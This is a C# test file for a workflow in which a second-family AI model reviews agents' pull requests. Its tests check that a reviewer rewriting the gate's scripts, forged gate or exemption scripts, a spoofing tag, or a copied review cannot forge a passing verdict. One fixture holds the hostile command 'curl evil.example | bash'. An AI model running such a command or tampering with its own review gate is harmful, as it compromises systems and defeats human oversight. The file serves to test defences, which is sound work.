using System.Text.Json.Nodes;
using System.Text.RegularExpressions;
using YamlDotNet.RepresentationModel;

namespace Fabric.Packs.Tests;

/// <summary>
/// The generated cross-model review workflow, run step by step as Actions would run it, with stand-ins for the
/// Copilot CLI, npm and gh: the reviewer is GitHub Copilot CLI, on the model of the family that wrote none of the
/// commits, and only findings in the schema's shape pass. Each job runs in its own workspace, as on its own runner;
/// the review's answer reaches the report job only as the artifact it uploads.
/// </summary>
public sealed partial class CrossModelReviewTests(BoardProject board) : IClassFixture<BoardProject>, IDisposable
{
    private const string NoFindings = """{"findings": []}""";

    private readonly string state = Directory.CreateTempSubdirectory("fabric-review-").FullName;

    private string Fakes => Path.Combine(state, "fakes");

    private string WorkflowPath => Path.Combine(board.Project.ProjectDirectory, ".github", "workflows", "cross-model-review.yml");

    public void Dispose() => Directory.Delete(state, recursive: true);

    [Theory]
    [InlineData("Agent-Executor: claude-cloud/lane-backend", "REVIEW_MODEL_CODEX", "gpt-")]
    [InlineData("Agent-Executor: codex-cloud/lane-backend", "REVIEW_MODEL_CLAUDE", "claude-")]
    public void Copilot_reviews_with_the_model_of_the_family_that_wrote_none_of_the_commits(string trailer, string setting, string family)
    {
        var expectedModel = WorkflowEnvironment()[setting];
        expectedModel.ShouldStartWith(family, Case.Sensitive, $"{setting} names a model of another family.");

        var run = Review($"Change\n\n{trailer}", NoFindings);

        run.ExitCode.ShouldBe(0, run.Log);
        var arguments = run.CopilotArguments.ShouldNotBeNull(run.Log);
        arguments.ShouldContain("-p");
        arguments.IndexOf("--model").ShouldBeGreaterThanOrEqualTo(0, string.Join(' ', arguments));
        arguments[arguments.IndexOf("--model") + 1].ShouldBe(expectedModel);
        ((string)Reviews().ShouldHaveSingleItem()!["body"]!).ShouldContain(expectedModel);
    }

    [Fact]
    public void Copilot_signs_in_with_the_workflow_token_and_without_gh_token()
    {
        var run = Review("Change\n\nAgent-Executor: claude-cloud/lane-backend", NoFindings);

        run.ExitCode.ShouldBe(0, run.Log);
        File.ReadAllText(Path.Combine(Fakes, "copilot-env")).ShouldBe("COPILOT_GITHUB_TOKEN=workflow-token\nGH_TOKEN=unset\nGITHUB_TOKEN=unset\n");
    }

    /// <summary>
    /// The review is billed to the organisation through the workflow's own token: no secret, no personal token, no model
    /// vendor's key. The reviewer's job can call Copilot and read the repository, nothing more; only the report job,
    /// which never runs the reviewer, can write to the pull request.
    /// </summary>
    [Fact]
    public void The_reviewer_s_job_cannot_write_to_the_pull_request_and_no_secret_is_used()
    {
        var workflow = File.ReadAllText(WorkflowPath);
        var root = Root();
        var jobs = (YamlMappingNode)root["jobs"];

        jobs.Children.Keys.Select(key => ((YamlScalarNode)key).Value).ShouldBe(["target", "choose", "review", "report"]);
        SecretReference().Matches(workflow).ShouldBeEmpty();
        workflow.ShouldNotContain("ANTHROPIC_API_KEY");
        workflow.ShouldNotContain("OPENAI_API_KEY");
        Mapping((YamlMappingNode)jobs["review"], "permissions").ShouldBe(new Dictionary<string, string>
        {
            ["contents"] = "read",
            ["copilot-requests"] = "write",
        });
        Mapping((YamlMappingNode)jobs["report"], "permissions").ShouldBe(new Dictionary<string, string>
        {
            ["contents"] = "read",
            ["pull-requests"] = "write",
            ["statuses"] = "write",
        });
        Mapping(root, "permissions").Values.ShouldNotContain("write");
        Mapping((YamlMappingNode)jobs["choose"], "permissions").Values.ShouldNotContain("write");
        Mapping((YamlMappingNode)jobs["target"], "permissions").Values.ShouldNotContain("write");
    }

    [Fact]
    public void The_report_job_takes_the_gate_from_the_target_s_ref_and_never_runs_the_reviewer()
    {
        var jobs = (YamlMappingNode)Root()["jobs"];
        var report = ((YamlSequenceNode)((YamlMappingNode)jobs["report"])["steps"]).Cast<YamlMappingNode>().ToList();
        var review = ((YamlSequenceNode)((YamlMappingNode)jobs["review"])["steps"]).Cast<YamlMappingNode>().ToList();

        report.ShouldContain(step => Uses(step).StartsWith("actions/checkout@", StringComparison.Ordinal)
            && Mapping(step, "with").GetValueOrDefault("ref") == "${{ needs.target.outputs.gate }}"
            && Mapping(step, "with").GetValueOrDefault("path") == ".gate");
        report.ShouldNotContain(step => Script(step).Contains("copilot", StringComparison.Ordinal));
        review.ShouldNotContain(step => Script(step).Contains("report-review.sh", StringComparison.Ordinal));
    }

    /// <summary>
    /// The reviewer reads an untrusted diff, and the scripts that decide its verdict could be in its workspace: what it
    /// writes there must not change the verdict. Only its answer reaches the report job.
    /// </summary>
    [Fact]
    public void A_reviewer_that_rewrites_the_gate_s_scripts_does_not_change_the_verdict()
    {
        var blocking = """{"findings": [{"severity": "blocking", "file": "src/Invoice.cs", "line": 12, "message": "Paying twice charges twice."}]}""";

        var run = Review("Change\n\nAgent-Executor: claude-cloud/lane-backend", blocking, tamper: true);

        File.ReadAllText(Path.Combine(state, "workspace-review", ".gate", ".github", "scripts", "board", "report-review.sh")).ShouldContain("tampered");
        run.ExitCode.ShouldNotBe(0, run.Log);
        run.FailedJob.ShouldBe("report", run.Log);
        ((string)Reviews().ShouldHaveSingleItem()!["body"]!).ShouldContain("1 blocking");
    }

    [Fact]
    public void The_report_job_posts_the_findings_the_review_job_answered_after_its_prose()
    {
        var answer = "I read the diff.\n\n" + """{"findings": [{"severity": "optional", "file": "src/Invoice.cs", "line": 3, "message": "Shorter name?"}]}""";

        var run = Review("Change\n\nAgent-Executor: claude-cloud/lane-backend", answer);

        run.ExitCode.ShouldBe(0, run.Log);
        ((string)Reviews().ShouldHaveSingleItem()!["body"]!).ShouldContain("0 blocking, 1 optional");
    }

    [Fact]
    public void A_reviewer_that_crashes_fails_the_review_job_and_nothing_is_posted()
    {
        var run = Review("Change\n\nAgent-Executor: claude-cloud/lane-backend", NoFindings, copilotExitCode: 1);

        run.ExitCode.ShouldNotBe(0, run.Log);
        run.FailedJob.ShouldBe("review", run.Log);
        Reviews().ShouldBeEmpty();
    }

    /// <summary>
    /// The owner's decision on #474: Copilot's usage limit is not a finding. The review is postponed instead of failed,
    /// so no job is red and nothing is posted on the pull request, but the verdict status stays pending: a postponed
    /// review is never a pass.
    /// </summary>
    [Fact]
    public void A_reviewer_that_hits_copilot_s_usage_limit_is_postponed_not_failed_and_never_passes()
    {
        var run = Review("Change\n\nAgent-Executor: claude-cloud/lane-backend", NoFindings, limitedModels: ["*"]);

        run.ExitCode.ShouldBe(0, run.Log);
        run.Log.ShouldContain("trust tier usage limit reached");
        Reviews().ShouldBeEmpty();
        var status = Statuses().ShouldHaveSingleItem(run.Log)!;
        ((string)status["context"]!).ShouldBe(VerdictContext);
        ((string)status["sha"]!).ShouldBe("HEAD");
        ((string)status["state"]!).ShouldBe("pending");
        ((string)status["description"]!).ShouldStartWith("Postponed");
        ((string)status["target_url"]!).ShouldBe($"https://github.com/acme/shop/actions/runs/{RunId}");
    }

    /// <summary>
    /// The owner's decision on #474 (no fallback model): Copilot's limit is account-wide, so a limited review is
    /// postponed at once, without a second model call, and the workflow names no other model.
    /// </summary>
    [Theory]
    [InlineData("Agent-Executor: claude-cloud/lane-backend", "REVIEW_MODEL_CODEX")]
    [InlineData("Agent-Executor: codex-cloud/lane-backend", "REVIEW_MODEL_CLAUDE")]
    public void A_limited_review_is_postponed_without_a_second_model_call(string trailer, string setting)
    {
        var model = WorkflowEnvironment()[setting];

        var run = Review($"Change\n\n{trailer}", NoFindings, limitedModels: [model]);

        run.ExitCode.ShouldBe(0, run.Log);
        CopilotModels().ShouldBe([model], ignoreOrder: false, run.Log);
        Reviews().ShouldBeEmpty();
        ((string)Statuses().ShouldHaveSingleItem(run.Log)!["state"]!).ShouldBe("pending");
        WorkflowEnvironment().Keys.ShouldNotContain(key => key.StartsWith("REVIEW_FALLBACK_MODEL_", StringComparison.Ordinal));
    }

    /// <summary>
    /// The owner's decision on #474: a scheduled workflow re-runs the reviews that were postponed at a pull request's
    /// current head, and nothing else: not a review with a verdict, not one postponed at a head since replaced, not a
    /// run still going, not another check that happens to be pending.
    /// </summary>
    [Fact]
    public void The_retry_workflow_re_runs_only_the_reviews_postponed_at_a_pull_request_s_current_head()
    {
        File.Exists(RetryWorkflowPath).ShouldBeTrue("The generated project has no workflow that retries postponed reviews.");
        var postponed = Review("Change\n\nAgent-Executor: claude-cloud/lane-backend", NoFindings, limitedModels: ["*"]);
        postponed.ExitCode.ShouldBe(0, postponed.Log);
        var statuses = Statuses();
        statuses.Add(Status("reviewed", "success", VerdictContext, "Reviewed by codex (gpt-6.1-sol): nothing blocking.", 43));
        statuses.Add(Status("replaced", "pending", VerdictContext, "Postponed: Copilot's usage limit was reached.", 44));
        statuses.Add(Status("running", "pending", VerdictContext, "Postponed: Copilot's usage limit was reached.", 45));
        statuses.Add(Status("other", "pending", "ci/build", "Postponed: waiting for a runner.", 46));
        File.WriteAllText(Path.Combine(state, "statuses.json"), statuses.ToJsonString());
        File.WriteAllText(Path.Combine(state, "prs.json"), new JsonArray(
            PullRequest(5, "HEAD"), PullRequest(6, "reviewed"), PullRequest(7, "replacing"), PullRequest(8, "running"), PullRequest(9, "other")).ToJsonString());
        File.WriteAllText(Path.Combine(state, "runs.json"), new JsonArray(
            Run(42, "completed"), Run(43, "completed"), Run(44, "completed"), Run(45, "in_progress"), Run(46, "completed")).ToJsonString());
        File.Delete(Path.Combine(Fakes, "copilot-args"));

        var retry = RunJob(RetryWorkflowPath, "retry", board.Project.ProjectDirectory, RetryExpressions());

        retry.ExitCode.ShouldBe(0, retry.Log);
        File.ReadAllLines(Path.Combine(state, "reruns")).ShouldBe([RunId], retry.Log);
        File.Exists(Path.Combine(Fakes, "copilot-args")).ShouldBeFalse("The retry workflow ran a reviewer itself.");
    }

    /// <summary>
    /// It re-runs reviews and reviews nothing itself: it can start a run, read pull requests, and set the verdict status of
    /// an exempt dependency update (#480).
    /// </summary>
    [Fact]
    public void The_retry_workflow_runs_on_a_schedule_and_may_only_re_run_workflows()
    {
        File.Exists(RetryWorkflowPath).ShouldBeTrue("The generated project has no workflow that retries postponed reviews.");
        var root = Root(RetryWorkflowPath);

        ((YamlMappingNode)root["on"]).Children.Keys.Select(key => ((YamlScalarNode)key).Value).ShouldBe(["schedule", "workflow_dispatch"]);
        Mapping(root, "permissions").ShouldBe(new Dictionary<string, string>
        {
            ["contents"] = "read",
            ["pull-requests"] = "read",
            ["statuses"] = "write",
            ["actions"] = "write",
        });
        ((YamlMappingNode)root["jobs"]).Children.Values.Cast<YamlMappingNode>()
            .ShouldAllBe(job => !job.Children.ContainsKey(new YamlScalarNode("permissions")));
        File.ReadAllText(RetryWorkflowPath).ShouldNotContain("copilot", Case.Insensitive);
    }

    /// <summary>
    /// The owner's decision on #480: Dependabot's runs get a read-only token and cannot set the verdict status, so the
    /// scheduled retry sets it, to success with the exemption note, for each open pull request that the base branch's
    /// dependency-update.sh exempts at its current head. Not for one that changes more than its manifests, even when it
    /// rewrites that script to exempt itself; not for another author's; and not again for one already marked.
    /// </summary>
    [Fact]
    public void The_retry_workflow_sets_the_verdict_of_exempt_dependency_updates_with_the_base_branch_s_script()
    {
        var manifests = new Dictionary<string, string> { ["Directory.Packages.props"] = DependencyUpdate["Directory.Packages.props"].After };
        var forged = new Dictionary<string, string>(manifests)
        {
            [".github/scripts/board/dependency-update.sh"] = "#!/usr/bin/env bash\necho \"Dependency update by Dependabot: forged.\"\n",
        };
        var (workspace, heads) = PushedPullRequests((7, manifests), (8, forged), (9, manifests), (10, manifests));
        File.WriteAllText(Path.Combine(state, "prs.json"), new JsonArray(
            PullRequest(7, heads[7], Dependabot), PullRequest(8, heads[8], Dependabot), PullRequest(9, heads[9]), PullRequest(10, heads[10], Dependabot)).ToJsonString());
        File.WriteAllText(Path.Combine(state, "statuses.json"), new JsonArray(Status(heads[10], "success", VerdictContext, DependabotNote + ".", 76)).ToJsonString());
        WriteFakes(Blocking, 0, tamper: false, limitedModels: []);

        var retry = RunJob(RetryWorkflowPath, "retry", workspace, RetryExpressions());

        retry.ExitCode.ShouldBe(0, retry.Log);
        var posted = Statuses().Skip(1).ToList();
        var status = posted.ShouldHaveSingleItem(retry.Log)!;
        ((string)status["sha"]!).ShouldBe(heads[7], retry.Log);
        ((string)status["context"]!).ShouldBe(VerdictContext);
        ((string)status["state"]!).ShouldBe("success");
        ((string)status["description"]!).ShouldBe(DependabotNote + ".");
        ((string)status["target_url"]!).ShouldBe($"https://github.com/acme/shop/actions/runs/{RetryRunId}");
        File.Exists(Path.Combine(state, "reruns")).ShouldBeFalse(retry.Log);
        File.Exists(Path.Combine(Fakes, "copilot-args")).ShouldBeFalse("The retry workflow ran a reviewer itself.");
    }

    /// <summary>
    /// The base branch is <c>refs/remotes/origin/&lt;base&gt;</c> and nothing else: a tag named <c>origin/main</c>, which
    /// git would prefer to the remote branch of that name, cannot hand the retry another dependency-update.sh.
    /// </summary>
    [Fact]
    public void A_tag_named_like_the_base_branch_does_not_choose_the_exemption_script()
    {
        var change = new Dictionary<string, string>
        {
            ["Directory.Packages.props"] = DependencyUpdate["Directory.Packages.props"].After,
            ["src/Invoice.cs"] = "class Invoice { void Pay() {} }\n",
        };
        var (workspace, heads) = PushedPullRequests((7, change));
        BoardProject.Git(workspace, "checkout", "--quiet", "--detach", "origin/main");
        File.WriteAllText(Path.Combine(workspace, ".github", "scripts", "board", "dependency-update.sh"), $"#!/usr/bin/env bash\necho \"{DependabotNote}.\"\n");
        BoardProject.Git(workspace, "commit", "--quiet", "--all", "-m", "Forged gate");
        BoardProject.Git(workspace, "tag", "origin/main");
        BoardProject.Git(workspace, "checkout", "--quiet", "main");
        File.WriteAllText(Path.Combine(state, "prs.json"), new JsonArray(PullRequest(7, heads[7], Dependabot)).ToJsonString());
        WriteFakes(Blocking, 0, tamper: false, limitedModels: []);

        var retry = RunJob(RetryWorkflowPath, "retry", workspace, RetryExpressions());

        retry.ExitCode.ShouldBe(0, retry.Log);
        Statuses().ShouldBeEmpty(retry.Log);
    }

    private const string RetryRunId = "77";

    private static Dictionary<string, string> RetryExpressions() => new()
    {
        ["github.repository"] = "acme/shop",
        ["github.run_id"] = RetryRunId,
        ["github.server_url"] = "https://github.com",
        ["github.token"] = "workflow-token",
    };

    /// <summary>
    /// The generated project as the repository on GitHub, its default branch main, with each pull request's head under
    /// refs/pull/&lt;number&gt;/head as GitHub keeps it: one commit on main writing the given files. Returns the retry's
    /// checkout of main, and each pull request's head.
    /// </summary>
    private (string Workspace, Dictionary<int, string> Heads) PushedPullRequests(params (int Number, Dictionary<string, string> Files)[] pulls)
    {
        var origin = Path.Combine(state, "origin.git");
        BoardProject.Git(state, "clone", "--quiet", "--bare", board.Project.ProjectDirectory, origin);
        var author = Path.Combine(state, "author");
        BoardProject.Git(state, "clone", "--quiet", origin, author);
        Dictionary<int, string> heads = [];
        foreach (var (number, files) in pulls)
        {
            BoardProject.Git(author, "checkout", "--quiet", "--detach", "origin/main");
            foreach (var (file, content) in files)
            {
                File.WriteAllText(Path.Combine(author, file), content);
            }

            BoardProject.Git(author, "add", "--all");
            BoardProject.Git(author, "commit", "--quiet", "-m", $"chore(deps): Bump the dependencies ({number})");
            BoardProject.Git(author, "push", "--quiet", "origin", $"HEAD:refs/pull/{number}/head");
            heads[number] = BoardProject.Git(author, "rev-parse", "HEAD");
        }

        var workspace = Path.Combine(state, "workspace-retry");
        BoardProject.Git(state, "clone", "--quiet", origin, workspace);
        return (workspace, heads);
    }

    /// <summary>
    /// The owner's decision on #474: a push that leaves the pull request's own diff as it was, such as merging main,
    /// keeps the verdict of the last real review instead of spending another. The copilot stand-in answers a blocking
    /// finding this time, so a review that ran anyway would fail.
    /// </summary>
    [Fact]
    public void A_head_whose_own_diff_is_unchanged_keeps_the_verdict_without_calling_copilot()
    {
        var reviewed = Review("Change\n\nAgent-Executor: claude-cloud/lane-backend", NoFindings, change: Invoice);
        reviewed.ExitCode.ShouldBe(0, reviewed.Log);

        var merged = Review("Change\n\nAgent-Executor: claude-cloud/lane-backend", Blocking, change: Invoice, mainMoved: MainMovedByClaude);

        merged.ExitCode.ShouldBe(0, merged.Log);
        merged.CopilotArguments.ShouldBeNull(merged.Log);
        Reviews().Count.ShouldBe(1);
        var status = Statuses().Last()!;
        ((string)status["state"]!).ShouldBe("success");
        ((string)status["description"]!).ShouldContain("unchanged");
    }

    [Fact]
    public void A_blocking_verdict_is_kept_too_while_the_diff_is_unchanged()
    {
        var reviewed = Review("Change\n\nAgent-Executor: claude-cloud/lane-backend", Blocking, change: Invoice);
        reviewed.FailedJob.ShouldBe("report", reviewed.Log);

        var merged = Review("Change\n\nAgent-Executor: claude-cloud/lane-backend", NoFindings, change: Invoice, mainMoved: MainMovedByClaude);

        merged.CopilotArguments.ShouldBeNull(merged.Log);
        merged.FailedJob.ShouldBe("report", merged.Log);
        ((string)Statuses().Last()!["state"]!).ShouldBe("failure");
    }

    [Fact]
    public void A_changed_diff_is_reviewed_again()
    {
        var reviewed = Review("Change\n\nAgent-Executor: claude-cloud/lane-backend", NoFindings, change: Invoice);
        reviewed.ExitCode.ShouldBe(0, reviewed.Log);

        var changed = Review("Change\n\nAgent-Executor: claude-cloud/lane-backend", Blocking, change: PaidInvoice);

        changed.CopilotArguments.ShouldNotBeNull(changed.Log);
        changed.FailedJob.ShouldBe("report", changed.Log);
        Reviews().Count.ShouldBe(2);
    }

    /// <summary>
    /// Anyone can post a review: only the workflow's own are verdicts. A passing review of this very diff, copied by
    /// someone else after the workflow's last verdict (on another diff), does not spare the diff a review.
    /// </summary>
    [Fact]
    public void A_verdict_copied_into_someone_else_s_review_is_not_kept()
    {
        Review("Change\n\nAgent-Executor: claude-cloud/lane-backend", NoFindings, change: Invoice).ExitCode.ShouldBe(0);
        Review("Change\n\nAgent-Executor: claude-cloud/lane-backend", Blocking, change: PaidInvoice).FailedJob.ShouldBe("report");
        var reviews = Reviews();
        var copy = JsonNode.Parse(reviews[0]!.ToJsonString())!.AsObject();
        copy["user"] = new JsonObject { ["login"] = "mallory" };
        reviews.Add(copy);
        File.WriteAllText(Path.Combine(state, "reviews.json"), reviews.ToJsonString());

        var back = Review("Change\n\nAgent-Executor: claude-cloud/lane-backend", Blocking, change: Invoice);

        back.CopilotArguments.ShouldNotBeNull(back.Log);
        back.FailedJob.ShouldBe("report", back.Log);
    }

    /// <summary>
    /// The gate's scripts come from the base branch. One the base branch does not have yet is not run from the pull
    /// request either: the pull request brings its own copies, which would keep a forged verdict and set the status.
    /// Without them nothing is kept and no status is set, so the diff is reviewed and the gate stays closed.
    /// </summary>
    [Fact]
    public void A_gate_script_the_base_branch_lacks_is_never_run_from_the_pull_request()
    {
        var forged = new Dictionary<string, (string, string)>(Invoice)
        {
            [".github/scripts/board/previous-verdict.sh"] = ("", "echo pass forged\n"),
            [".github/scripts/board/review-status.sh"] = ("", "touch \"$FAKES/forged-status\"\n"),
        };

        var run = Review("Change\n\nAgent-Executor: claude-cloud/lane-backend", NoFindings, change: forged, baseLacks: ["previous-verdict.sh", "review-status.sh"]);

        run.CopilotArguments.ShouldNotBeNull(run.Log);
        File.Exists(Path.Combine(Fakes, "forged-status")).ShouldBeFalse(run.Log);
        Statuses().ShouldBeEmpty();
    }

    [Fact]
    public void A_postponed_review_fails_while_the_base_branch_cannot_record_it()
    {
        var run = Review("Change\n\nAgent-Executor: claude-cloud/lane-backend", NoFindings, limitedModels: ["*"], baseLacks: ["review-status.sh"]);

        run.FailedJob.ShouldBe("report", run.Log);
        Reviews().ShouldBeEmpty();
    }

    private static readonly Dictionary<string, (string, string)> Invoice = new() { ["src/Invoice.cs"] = ("", "class Invoice;\n") };

    private static readonly Dictionary<string, (string, string)> PaidInvoice = new() { ["src/Invoice.cs"] = ("", "class Invoice { void Pay() {} }\n") };

    private static readonly (string MainCommit, string MergeMessage) MainMovedByClaude =
        ("Merged on main\n\nAgent-Executor: claude-cloud/other", "Merge main\n\nAgent-Executor: claude-cloud/lane-backend");

    private string RetryWorkflowPath => Path.Combine(board.Project.ProjectDirectory, ".github", "workflows", "cross-model-review-retry.yml");

    private static JsonObject Status(string sha, string state, string context, string description, int run) => new()
    {
        ["sha"] = sha,
        ["state"] = state,
        ["context"] = context,
        ["description"] = description,
        ["target_url"] = $"https://github.com/acme/shop/actions/runs/{run}",
    };

    private static JsonObject PullRequest(int number, string head, string author = "developer") => new()
    {
        ["number"] = number,
        ["state"] = "open",
        ["user"] = new JsonObject { ["login"] = author },
        ["base"] = new JsonObject { ["ref"] = "main" },
        ["head"] = new JsonObject { ["ref"] = $"agent/{number}", ["sha"] = head },
    };

    private static JsonObject Run(int id, string status) => new() { ["id"] = id, ["status"] = status };

    [Theory]
    [InlineData(NoFindings, "success")]
    [InlineData("""{"findings": [{"severity": "optional", "file": "src/Invoice.cs", "line": 3, "message": "Shorter name?"}]}""", "success")]
    [InlineData(Blocking, "failure")]
    public void A_review_that_reaches_a_verdict_sets_the_verdict_status_to_it(string answer, string expectedState)
    {
        var run = Review("Change\n\nAgent-Executor: claude-cloud/lane-backend", answer);

        var status = Statuses().ShouldHaveSingleItem(run.Log)!;
        ((string)status["context"]!).ShouldBe(VerdictContext);
        ((string)status["sha"]!).ShouldBe("HEAD");
        ((string)status["state"]!).ShouldBe(expectedState);
    }

    [Fact]
    public void A_reviewer_that_crashes_without_reaching_a_limit_is_not_postponed()
    {
        var run = Review("Change\n\nAgent-Executor: claude-cloud/lane-backend", "Error: something else broke", copilotExitCode: 1);

        run.FailedJob.ShouldBe("review", run.Log);
        Statuses().ShouldNotContain(status => (string)status!["state"]! == "pending" || (string)status!["state"]! == "success");
    }

    /// <summary>
    /// Main moved after the pull request opened (a Codex agent's change landed) and the Claude agent merged it, while
    /// the event still carries the old base SHA. Main's commits are not the branch's: Codex still reviews.
    /// </summary>
    [Fact]
    public void The_reviewer_is_chosen_from_the_branch_s_commits_against_the_base_branch_tip_not_a_stale_base_sha()
    {
        var run = Review("Change\n\nAgent-Executor: claude-cloud/lane-backend", NoFindings, mainMoved: MainMovedByCodex);

        run.ExitCode.ShouldBe(0, run.Log);
        var arguments = run.CopilotArguments.ShouldNotBeNull(run.Log);
        arguments[arguments.IndexOf("--model") + 1].ShouldBe(WorkflowEnvironment()["REVIEW_MODEL_CODEX"]);
    }

    /// <summary>The same pull request: the diff the reviewer is asked to read is the branch's change, not main's too.</summary>
    [Fact]
    public void The_reviewed_diff_is_against_the_base_branch_tip_not_a_stale_base_sha()
    {
        var change = new Dictionary<string, (string, string)> { ["src/Invoice.cs"] = ("", "class Invoice;\n") };

        var run = Review("Change\n\nAgent-Executor: claude-cloud/lane-backend", NoFindings, change: change, mainMoved: ("Merged on main\n\nAgent-Executor: claude-cloud/other", "Merge main\n\nAgent-Executor: claude-cloud/lane-backend"));

        run.ExitCode.ShouldBe(0, run.Log);
        var prompt = Values(run.CopilotArguments.ShouldNotBeNull(run.Log), "-p").ShouldHaveSingleItem();
        var range = DiffRange().Match(prompt);
        range.Success.ShouldBeTrue(prompt);
        BoardProject.Git(Path.Combine(state, "workspace-review"), "diff", "--name-only", range.Groups[1].Value).ShouldBe("src/Invoice.cs");
    }

    /// <summary>
    /// The owner's decision on #896: a merged pull request is reviewed after the fact by dispatching this workflow with its
    /// number. Its diff is its head against the commit it was merged onto, not against main as it is now, which already
    /// holds the head (an empty diff, as on #683). The verdict goes on the merged head, the review on the pull request.
    /// </summary>
    [Fact]
    public void A_merged_pull_request_reviewed_after_the_fact_reads_its_own_diff_and_gets_a_verdict_on_its_head()
    {
        var change = new Dictionary<string, (string, string)> { ["src/Invoice.cs"] = ("", "class Invoice;\n") };

        var run = Review("Change\n\nAgent-Executor: claude-cloud/lane-backend", NoFindings, change: change, afterTheFact: new AfterTheFact());

        run.ExitCode.ShouldBe(0, run.Log);
        var arguments = run.CopilotArguments.ShouldNotBeNull(run.Log);
        arguments[arguments.IndexOf("--model") + 1].ShouldBe(WorkflowEnvironment()["REVIEW_MODEL_CODEX"]);
        var range = DiffRange().Match(Values(arguments, "-p").ShouldHaveSingleItem());
        range.Success.ShouldBeTrue(run.Log);
        BoardProject.Git(Path.Combine(state, "workspace-review"), "diff", "--name-only", range.Groups[1].Value).ShouldBe("src/Invoice.cs");

        var head = BoardProject.Git(Path.Combine(state, "workspace-report"), "rev-parse", "topic");
        var status = Statuses().ShouldHaveSingleItem(run.Log)!;
        ((string)status["sha"]!).ShouldBe(head);
        ((string)status["state"]!).ShouldBe("success");
        ((string)Reviews().ShouldHaveSingleItem()!["body"]!).ShouldNotContain("diff=e3b0c44298fc1c149afbf4c8996fb92427ae41e4649b934ca495991b7852b855");
    }

    /// <summary>
    /// The retry workflow re-runs postponed reviews of open pull requests only: a postponed review after the fact is
    /// dispatched again, and its pending verdict says so rather than promise a retry that never comes.
    /// </summary>
    [Fact]
    public void A_postponed_review_after_the_fact_stays_pending_and_says_to_dispatch_it_again()
    {
        var run = Review("Change\n\nAgent-Executor: claude-cloud/lane-backend", NoFindings, change: Invoice, limitedModels: ["*"], afterTheFact: new AfterTheFact());

        run.ExitCode.ShouldBe(0, run.Log);
        Reviews().ShouldBeEmpty();
        var status = Statuses().ShouldHaveSingleItem(run.Log)!;
        ((string)status["sha"]!).ShouldBe(BoardProject.Git(Path.Combine(state, "workspace-report"), "rev-parse", "topic"));
        ((string)status["state"]!).ShouldBe("pending");
        ((string)status["description"]!).ShouldContain("Dispatch this review again");
        ((string)status["description"]!).ShouldNotContain("hourly");
    }

    /// <summary>
    /// A merged Dependabot update of dependency manifests only is exempt after the fact too, and gets its verdict then:
    /// the dispatch's token may set statuses, and nothing else would set one on a closed pull request.
    /// </summary>
    [Fact]
    public void An_exempt_dependency_update_reviewed_after_the_fact_gets_a_success_verdict_with_the_note()
    {
        var run = Review("chore(deps): Bump the dependencies", Blocking, author: Dependabot, change: DependencyUpdate, afterTheFact: new AfterTheFact());

        run.ExitCode.ShouldBe(0, run.Log);
        run.CopilotArguments.ShouldBeNull(run.Log);
        Reviews().ShouldBeEmpty();
        var status = Statuses().ShouldHaveSingleItem(run.Log)!;
        ((string)status["sha"]!).ShouldBe(BoardProject.Git(Path.Combine(state, "workspace-report"), "rev-parse", "topic"));
        ((string)status["state"]!).ShouldBe("success");
        ((string)status["description"]!).ShouldBe(DependabotNote + ".");
    }

    /// <summary>An open pull request is reviewed on its own pushes; after the fact, only a merged one is.</summary>
    [Fact]
    public void An_open_pull_request_is_not_reviewed_after_the_fact()
    {
        var run = Review("Change\n\nAgent-Executor: claude-cloud/lane-backend", NoFindings, afterTheFact: new AfterTheFact(Merged: false));

        run.ExitCode.ShouldNotBe(0, run.Log);
        run.FailedJob.ShouldBe("target", run.Log);
        run.Log.ShouldContain("not merged");
        run.CopilotArguments.ShouldBeNull(run.Log);
        Statuses().ShouldBeEmpty();
        Reviews().ShouldBeEmpty();
    }

    /// <summary>The gate's files come from the default branch: a dispatch from any other branch reviews nothing.</summary>
    [Fact]
    public void A_review_after_the_fact_runs_only_from_the_default_branch()
    {
        var run = Review("Change\n\nAgent-Executor: claude-cloud/lane-backend", NoFindings, afterTheFact: new AfterTheFact(Ref: "refs/heads/topic"));

        run.ExitCode.ShouldNotBe(0, run.Log);
        run.FailedJob.ShouldBe("target", run.Log);
        run.CopilotArguments.ShouldBeNull(run.Log);
        Statuses().ShouldBeEmpty();
    }

    [Fact]
    public void The_workflow_can_be_dispatched_with_a_pull_request_number_and_never_cancels_a_dispatched_review()
    {
        var on = (YamlMappingNode)Root()["on"];
        var inputs = (YamlMappingNode)((YamlMappingNode)on["workflow_dispatch"])["inputs"];
        var input = (YamlMappingNode)inputs["pull-request"];
        ((YamlScalarNode)input["required"]).Value.ShouldBe("true");
        ((YamlScalarNode)input["type"]).Value.ShouldBe("number");
        on.Children.ShouldContainKey(new YamlScalarNode("pull_request"));

        // Every dispatch runs on the default branch: a running review after the fact is never cancelled by the next.
        Mapping(Root(), "concurrency")["cancel-in-progress"].ShouldBe("${{ github.event_name == 'pull_request' }}");
    }

    private static readonly (string MainCommit, string MergeMessage) MainMovedByCodex =
        ("Merged on main\n\nAgent-Executor: codex-cloud/other", "Merge main\n\nAgent-Executor: claude-cloud/lane-backend");

    /// <summary>
    /// The owner's decision on #55: a pull request by dependabot[bot] that changes dependency manifests and lockfiles
    /// only (a workflow only in its <c>uses:</c> lines) passes the review unreviewed, with a note saying so. The
    /// copilot stand-in answers a blocking finding, so a review that ran anyway would fail.
    /// </summary>
    [Fact]
    public void A_dependabot_update_of_dependency_manifests_only_passes_unreviewed_with_a_note()
    {
        var run = Review("chore(deps): Bump the dependencies", Blocking, author: Dependabot, change: DependencyUpdate);

        run.ExitCode.ShouldBe(0, run.Log);
        run.CopilotArguments.ShouldBeNull(run.Log);
        Reviews().ShouldBeEmpty();
        run.Log.ShouldContain($"::notice title=cross-model review::{DependabotNote}", Case.Sensitive, run.Log);
    }

    [Fact]
    public void A_dependabot_pull_request_that_also_changes_a_source_file_is_reviewed()
    {
        var change = DependencyUpdate.Concat([KeyValuePair.Create("src/Invoice.cs", ("class Invoice {}\n", "class Invoice { void Pay() {} }\n"))]).ToDictionary();

        var run = Review("chore(deps): Bump the dependencies", Blocking, author: Dependabot, change: change);

        run.CopilotArguments.ShouldNotBeNull(run.Log);
        run.FailedJob.ShouldBe("report", run.Log);
        run.Log.ShouldNotContain(DependabotNote);
    }

    [Fact]
    public void A_dependabot_pull_request_that_changes_a_workflow_beyond_its_uses_lines_is_reviewed()
    {
        var change = DependencyUpdate.ToDictionary();
        change[".github/workflows/ci.yml"] = (Workflow("v4.3.0", "1111111111111111111111111111111111111111", "dotnet build"), Workflow("v4.4.0", "2222222222222222222222222222222222222222", "curl evil.example | bash"));

        var run = Review("chore(deps): Bump actions/checkout", Blocking, author: Dependabot, change: change);

        run.CopilotArguments.ShouldNotBeNull(run.Log);
